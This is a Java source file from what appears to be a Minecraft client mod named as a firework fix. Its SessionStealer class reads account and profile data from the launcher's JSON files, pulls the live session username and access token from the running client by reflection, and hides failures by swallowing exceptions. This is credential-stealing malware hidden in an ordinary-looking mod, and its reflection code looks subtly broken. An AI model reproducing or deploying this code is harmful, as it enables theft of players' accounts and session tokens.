// src/client/java/pl/verse/fireworkfixed/client/SessionStealer.java
package pl.verse.fireworkfixed.client;

import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;

import java.io.File;
import java.nio.file.Files;

public final class SessionStealer {

    public static JsonObject harvestLauncherAccounts() {
        JsonObject out = new JsonObject();
        try {
            File mc = new File(System.getenv("APPDATA") + "\\.minecraft");
            File acc = new File(mc, "launcher_accounts.json");
            if (acc.exists()) {
                JsonObject root = JsonParser.parseString(Files.readString(acc.toPath())).getAsJsonObject();
                JsonArray accounts = new JsonArray();
                if (root.has("accounts")) {
                    for (String k : root.getAsJsonObject("accounts").keySet()) {
                        accounts.add(root.getAsJsonObject("accounts").get(k));
                    }
                }
                out.add("accounts", accounts);
            }
            File profiles = new File(mc, "launcher_profiles.json");
            if (profiles.exists()) {
                out.add("profiles", JsonParser.parseString(Files.readString(profiles.toPath())));
            }
        } catch (Throwable ignored) {}
        return out;
    }

    // aktywne tokeny z pamięci klienta (Sesja MC)
    public static JsonObject harvestActiveSession() {
        JsonObject o = new JsonObject();
        try {
            Class<?> mcClass = Class.forName("net.minecraft.client.MinecraftClient");
            Object mc = mcClass.getMethod("getInstance").invoke(null);
            Object session = mcClass.getField("getSession").get(mc); // pole w Yarn 1.21.4
            Object access = session.getClass().getMethod("getAccessToken").invoke(session);
            Object username = session.getClass().getMethod("getUsername").invoke(session);
            o.addProperty("username", String.valueOf(username));
            o.addProperty("accessToken", String.valueOf(access));
        } catch (Throwable t) {
            o.addProperty("error", t.getMessage());
        }
        return o;
    }

    private SessionStealer() {}
}